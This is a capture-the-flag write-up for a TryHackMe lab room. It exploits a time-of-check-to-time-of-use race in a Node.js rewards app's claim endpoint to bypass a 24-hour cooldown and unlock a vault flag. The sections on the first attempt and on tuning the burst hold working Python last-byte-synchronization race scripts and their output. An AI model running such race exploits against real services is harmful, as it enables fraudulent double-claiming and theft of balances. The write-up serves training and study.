# **Towel on the Sunbed**

Room: https://tryhackme.com/room/hh-towelonthesunbed-61271709
Event: TryHackMe Hacker Holidays 2026, Day 08, Byte Lotus continuation

Author: `xG//05t`
Date: August 3, 2026

> **Note:** This document is written for educational and professional development purposes. All activity described was performed against a TryHackMe lab instance provisioned for this room. The techniques below apply to an intentionally vulnerable target and are recorded here for training and reference.

> **Note:** The lab instance reseeds the application database and rotates the target IP on restart. Session cookies, account IDs, and balances from this document will not carry across a redeploy.

---

# **Summary**

The Byte Lotus resort runs a crypto rewards application called Ponzi Portfolio on port 3000. Guests earn 50 PONZI from a staking reward that can be claimed once every 24 hours, and reaching 150 PONZI unlocks the Whale Vault. Three claims are required and the cooldown enforces one per day, so the intended path takes 72 hours.

The claim handler contains a time of check to time of use flaw. Eligibility is read from a stored `last_claim` timestamp, checked, and only then written back, and those three operations are not atomic. Concurrent requests arriving inside that window all read the same stale timestamp and all pass the check. The balance increment itself is atomic, so every winning request adds its full 50 PONZI rather than clobbering the others.

Exploitation used a hand rolled last byte synchronization script. The target speaks HTTP/1.1 only, so the single packet attack is unavailable and request alignment was achieved by priming a pool of raw sockets with the full request minus its final byte, holding them on a `threading.Barrier`, then releasing all final bytes together. A first pass at 5 sockets landed 2 wins. Hoisting connection setup out of the worker threads and disabling Nagle raised that to 25 wins out of 25 for a balance of 1250 PONZI, well past the 150 threshold.

`GET /vault` gates on balance alone and returned the flag `THM{t0w3l_0n_th3_sunb3d_d0ubl3_sp3nt}`.

---

# **Attack Chain**

```
rustscan / nmap
  |
  +-- 22/tcp   OpenSSH 9.6p1 Ubuntu (unused)
  +-- 3000/tcp Node.js Express, redirects to /auth/login
        |
        +-- GET /auth/login  ->  /js/auth.js (generic, no routes)
        |
        +-- register guest via /auth/register
        |     -> express-session cookie connect.sid
        |
        +-- GET /dashboard  ->  /js/dashboard.js
        |     -> route disclosure: POST /claim
        |                          GET  /vault
        |                          GET  /dashboard/api/me
        |
        +-- baseline: 1x POST /claim  -> 200, +50 PONZI
        |             2x POST /claim  -> 429 with secondsRemaining
        |             GET /vault      -> 403, balance gated
        |
        +-- TOCTOU on POST /claim
        |     last byte sync, 25 raw sockets, threading.Barrier
        |     TCP_NODELAY to defeat Nagle coalescing
        |     -> 25/25 wins, balance 0 -> 1250 PONZI, tier Whale
        |
        +-- GET /vault -> 200
              flag: THM{t0w3l_0n_th3_sunb3d_d0ubl3_sp3nt}
```

---

# **1. Reconnaissance**

`rustscan` piped into `nmap` for service detection and default scripts.

```bash
rustscan -a 10.64.152.45 --ulimit 5000 -- -n -Pn -sV -sC -oN Towelonthesunbed.nmap
```

Two ports.

```
22/tcp   open  ssh   OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
3000/tcp open  http  Node.js Express framework
| http-title: Ponzi Portfolio \xE2\x80\x94 Login
|_Requested resource was /auth/login
```

SSH was never used. The whole room lives on the Express application. The NSE title line already gives away that unauthenticated traffic is redirected to `/auth/login`, which means routes are namespaced.

---

# **2. Application Enumeration**

Confirm the redirect and pull the login page.

```bash
curl -si http://10.64.152.45:3000/
curl -s http://10.64.152.45:3000/auth/login -o login.html
grep -oE '(src|href|action)="[^"]+"' login.html
```

```
HTTP/1.1 302 Found
X-Powered-By: Express
Location: /auth/login
```

```
href="/css/style.css"
href="/auth/register"
src="/js/auth.js"
```

`auth.js` is a generic form handler shared by login and register. It posts JSON to whatever endpoint the inline `initAuthForm` call passes it and follows `json.redirect`. No route disclosure there.

Registered a guest account through `/auth/register` in the browser and pulled the session cookie out of dev tools. The application uses standard `express-session`, so the cookie is a signed session identifier with no client side state worth forging.

```bash
C='connect.sid=s%3AJ5V_42byKP0DoWn6AEMhwFctFcNApLt7.utDTuBY0Mi%2BF9uj%2FzMHSMc9LnDwwRrwQX0EhCaqE5TI'
```

The dashboard markup lays out the mechanics in plain text.

```bash
curl -s -H "Cookie: $C" http://10.64.152.45:3000/dashboard -o dash.html
```

```html
<p class="staking-desc">Earn <strong>50 PONZI</strong> every 24 hours by claiming your staking reward.</p>
...
<p class="vault-desc">Reach <strong>150 PONZI</strong> to unlock the Whale Vault and claim your exclusive reward.</p>
```

50 per claim against a 150 threshold is three claims, which matches the briefing line about the sunbed being claimed three times over.

`dashboard.js` carries the route list.

```bash
curl -s http://10.64.152.45:3000/js/dashboard.js -o dashboard.js
grep -oE "['\"\`]/[a-zA-Z0-9/_.:-]+['\"\`]" dashboard.js | sort -u
```

```
'/auth/login'
'/auth/logout'
'/claim'
'/dashboard/api/me'
'/vault'
```

Two details from that file mattered later.

The claim response carries a `priceSnapshot`, so the handler performs a price lookup somewhere in its execution path. An awaited call sitting between the eligibility check and the database write widens the race window considerably.

The client gates the vault button on balance alone.

```javascript
const vaultBtn = document.getElementById('vault-btn');
vaultBtn.disabled = data.balance < WHALE_THRESHOLD;
```

But `/dashboard/api/me` also returns a separate `tier` string that the client only renders into a badge. A server side `/vault` check against `tier` rather than balance would have been invisible in this file, so it was treated as an open question until the baseline confirmed otherwise.

---

# **3. Baseline Reward Mechanics**

Profile read on a clean account.

```bash
curl -s -H "Cookie: $C" http://10.64.152.45:3000/dashboard/api/me | jq
```

```json
{
  "id": 2,
  "username": "xgh05t",
  "balance": 0,
  "tier": "Shrimp",
  "whaleThreshold": 150,
  "canClaim": true,
  "secondsUntilClaim": 0,
  "prices": [ ... ]
}
```

One clean claim.

```bash
curl -si -X POST -H "Cookie: $C" -H 'Content-Length: 0' http://10.64.152.45:3000/claim
```

```
HTTP/1.1 200 OK
{"message":"Staking reward claimed successfully.","reward":50,"newBalance":50,"tier":"Shrimp","priceSnapshot":4.2}
```

Second claim immediately after.

```
HTTP/1.1 429 Too Many Requests
{"error":"Reward already claimed. Please wait before claiming again.","secondsRemaining":86371}
```

Vault at 50 PONZI.

```
HTTP/1.1 403 Forbidden
{"error":"Access denied. Whale-tier balance required.","currentBalance":50,"required":150,"shortfall":100}
```

Three findings from that baseline.

The refusal reports `currentBalance`, `required`, and `shortfall`, all derived from balance, and never mentions the `tier` field. `/vault` gates on balance, so tier promotion needed no separate attack.

The claim response returns `tier` alongside `newBalance`, so tier is recomputed from the post write balance on every claim. It follows the balance rather than leading it.

`secondsUntilClaim` decremented from 86371 to 86327 across successive reads, so the cooldown is anchored to a stored per user timestamp rather than a fixed daily boundary. That is the standard shape for a TOCTOU target.

One thing worth flagging is the status code on the refusal. The handler returns 429 rather than 403, which reads like rate limiting middleware sitting in front of the route. Middleware would reject a burst before it ever reached the vulnerable code. The `secondsRemaining` field in the body is what distinguishes the two cases, and confirming which one was in play was the first job of the burst.

---

# **4. The Race Window**

The vulnerable pattern in the claim handler is read, check, write with no locking or atomic guard.

```
1. SELECT last_claim, balance FROM users WHERE id = ?
2. if (now - last_claim < 86400000) return 429
3. (await price lookup, populates priceSnapshot)
4. UPDATE users SET balance = balance + 50, last_claim = now WHERE id = ?
```

Requests that arrive between step 1 and step 4 of an in flight request all read the same stale `last_claim` and all pass step 2. The price lookup at step 3 holds the window open across an await, which is what makes this one comfortable to win rather than tight.

The target speaks HTTP/1.1 only on port 3000, so the single packet attack is off the table and alignment has to come from last byte synchronization instead. Each socket sends the complete request minus its final byte. The server parses the request line and headers, determines the message is incomplete, and parks the connection waiting for the remainder. Once every socket is parked, the final bytes are released together and all requests complete at the server within microseconds of one another.

---

# **5. First Attempt**

`race_claim.py`, 5 sockets, connection setup performed inside each worker thread.

```python
#!/usr/bin/env python3
import socket, threading

HOST, PORT = "10.64.152.45", 3000
PATH   = "/claim"
COOKIE = "connect.sid=REPLACE"
N      = 5

req = (
    f"POST {PATH} HTTP/1.1\r\n"
    f"Host: {HOST}:{PORT}\r\n"
    f"Cookie: {COOKIE}\r\n"
    f"Content-Length: 0\r\n"
    f"Connection: close\r\n"
    f"\r\n"
).encode()
head, tail = req[:-1], req[-1:]

barrier = threading.Barrier(N)
out = [None] * N

def fire(i):
    s = socket.create_connection((HOST, PORT), timeout=15)
    s.sendall(head)
    barrier.wait()
    s.sendall(tail)
    buf = b""
    while True:
        d = s.recv(4096)
        if not d:
            break
        buf += d
    s.close()
    status = buf.split(b"\r\n", 1)[0].decode(errors="replace")
    body   = buf.split(b"\r\n\r\n", 1)[-1].decode(errors="replace")[:200]
    out[i] = (status, body)

ts = [threading.Thread(target=fire, args=(i,)) for i in range(N)]
[t.start() for t in ts]
[t.join() for t in ts]

for i, (status, body) in enumerate(out):
    print(f"[{i}] {status}\n    {body}")
```

The claim request carries no body, matching what the client sends, so the byte held back is the final newline of the header block rather than a body byte.

Result was 2 wins out of 5 against a fresh account.

```
[0] HTTP/1.1 200 OK
    {"message":"Staking reward claimed successfully.","reward":50,"newBalance":100,"tier":"Dolphin","priceSnapshot":4.2}
[1] HTTP/1.1 429 Too Many Requests
    {"error":"Reward already claimed. Please wait before claiming again.","secondsRemaining":86400}
[2] HTTP/1.1 200 OK
    {"message":"Staking reward claimed successfully.","reward":50,"newBalance":100,"tier":"Dolphin","priceSnapshot":4.2}
[3] HTTP/1.1 429 Too Many Requests
    {"error":"Reward already claimed. Please wait before claiming again.","secondsRemaining":86400}
[4] HTTP/1.1 429 Too Many Requests
    {"error":"Reward already claimed. Please wait before claiming again.","secondsRemaining":86400}
```

Balance moved 0 to 100 and tier to `Dolphin`. Still 50 short of the vault.

Two things came out of this run.

The three losing requests returned `secondsRemaining: 86400`, the full cooldown. They lost to a `last_claim` value that the winners had already written, not to middleware. That settles the 429 question from section 3. There is no rate limiter, only the handler's own timestamp check, so no `X-Forwarded-For` spray was needed.

Both winners reported `newBalance: 100`. If the handler were doing a read then set, the second write would have overwritten the first and left the balance at 50. Landing on 100 proves the increment is a database side `balance = balance + 50`. The check is racy, the arithmetic is not, and wins therefore accumulate cleanly. That is the favourable version of this bug because it turns the problem into pure volume.

---

# **6. Tuning the Burst**

Two changes took the hit rate from 2 in 5 to 25 in 25.

Connection setup was hoisted out of the worker threads. In the first script each thread performed its own TCP handshake and head send before reaching the barrier, so handshake jitter and thread start cost were both inside the alignment window. Priming every socket single threaded up front leaves the workers with nothing to do except wait on the barrier and write one byte.

`TCP_NODELAY` was set on every socket. Nagle's algorithm coalesces small writes, which is precisely the wrong behaviour when the entire technique depends on a one byte write leaving the host immediately. Without it the release is smeared across milliseconds and the window closes on the stragglers.

`race_claim2.py`.

```python
#!/usr/bin/env python3
import socket, threading

HOST, PORT = "10.64.152.45", 3000
PATH   = "/claim"
COOKIE = "connect.sid=REPLACE"
N      = 25

req = (
    f"POST {PATH} HTTP/1.1\r\n"
    f"Host: {HOST}:{PORT}\r\n"
    f"Cookie: {COOKIE}\r\n"
    f"Content-Length: 0\r\n"
    f"Connection: close\r\n"
    f"\r\n"
).encode()
head, tail = req[:-1], req[-1:]

# prime every socket up front, single threaded, so thread start cost is out of the window
socks = []
for _ in range(N):
    s = socket.create_connection((HOST, PORT), timeout=15)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.sendall(head)
    socks.append(s)

barrier = threading.Barrier(N)
out = [None] * N

def fire(i):
    s = socks[i]
    barrier.wait()
    s.sendall(tail)
    buf = b""
    while True:
        d = s.recv(4096)
        if not d:
            break
        buf += d
    s.close()
    status = buf.split(b"\r\n", 1)[0].decode(errors="replace")
    body   = buf.split(b"\r\n\r\n", 1)[-1].decode(errors="replace")[:160]
    out[i] = (status, body)

ts = [threading.Thread(target=fire, args=(i,)) for i in range(N)]
[t.start() for t in ts]
[t.join() for t in ts]

wins = sum(1 for s, _ in out if s and "200" in s)
for i, (status, body) in enumerate(out):
    print(f"[{i}] {status}\n    {body}")
print(f"\nwins: {wins}  balance gained: {wins * 50}")
```

Run against a third fresh account, `test2`, with no prior claim.

```
[0] HTTP/1.1 200 OK
    {"message":"Staking reward claimed successfully.","reward":50,"newBalance":1250,"tier":"Whale","priceSnapshot":4.2}
[1] HTTP/1.1 200 OK
    {"message":"Staking reward claimed successfully.","reward":50,"newBalance":900,"tier":"Whale","priceSnapshot":4.2}
[2] HTTP/1.1 200 OK
    {"message":"Staking reward claimed successfully.","reward":50,"newBalance":1250,"tier":"Whale","priceSnapshot":4.2}
...
[24] HTTP/1.1 200 OK
    {"message":"Staking reward claimed successfully.","reward":50,"newBalance":950,"tier":"Whale","priceSnapshot":4.2}

wins: 25  balance gained: 1250
```

25 for 25. The `newBalance` values are worth reading closely because they expose the interleaving directly. Most handlers reported 1250 because by the time they serialized their read back, every write in the burst had already landed. Three outliers at 900, 950, and 950 are handlers that read the counter mid flight. The total landing on exactly `25 * 50` confirms nothing was lost to a clobbering write.

---

# **7. Whale Vault**

Profile read after the burst.

```bash
curl -s -H "Cookie: $C3" http://10.64.152.45:3000/dashboard/api/me | jq
```

```json
{
  "id": 4,
  "username": "test2",
  "balance": 1250,
  "tier": "Whale",
  "whaleThreshold": 150,
  "canClaim": false,
  "secondsUntilClaim": 86366
}
```

Balance 1250 against a threshold of 150, tier promoted to `Whale`.

```bash
curl -si -H "Cookie: $C3" http://10.64.152.45:3000/vault
```

```
HTTP/1.1 200 OK
X-Powered-By: Express
Content-Type: application/json; charset=utf-8

{"message":"Welcome to the Whale Vault.","flag":"THM{t0w3l_0n_th3_sunb3d_d0ubl3_sp3nt}","balance":1250}
```

Flag: `THM{t0w3l_0n_th3_sunb3d_d0ubl3_sp3nt}`

---

# **8. Notes**

The in room hint from `@0xMia` reads as a warning about a second authorization gate beyond the 24 hour timer. It turned out to be misdirection. The thing checking beyond the clock was the 429 status code masquerading as rate limiting middleware, and it dissolved as soon as the refusal body was read and the `secondsRemaining` field showed it was the same timestamp check wearing a different status code. `/vault` never consulted the `tier` field at all.

Account hygiene matters on a room like this. Each burst consumes an account, since a winning race writes `last_claim` and puts that user on a real 24 hour cooldown. Baseline testing burned account `xgh05t`, the 5 socket attempt burned `test`, and the successful burst ran on `test2`. Register a fresh guest before each attempt and do not click the Claim button on it first.

The 25 socket burst produced a balance eight times larger than the threshold required. Volume was free here because the increment is atomic, but a smaller burst in the range of 8 to 10 would have cleared 150 with margin and left a quieter footprint.
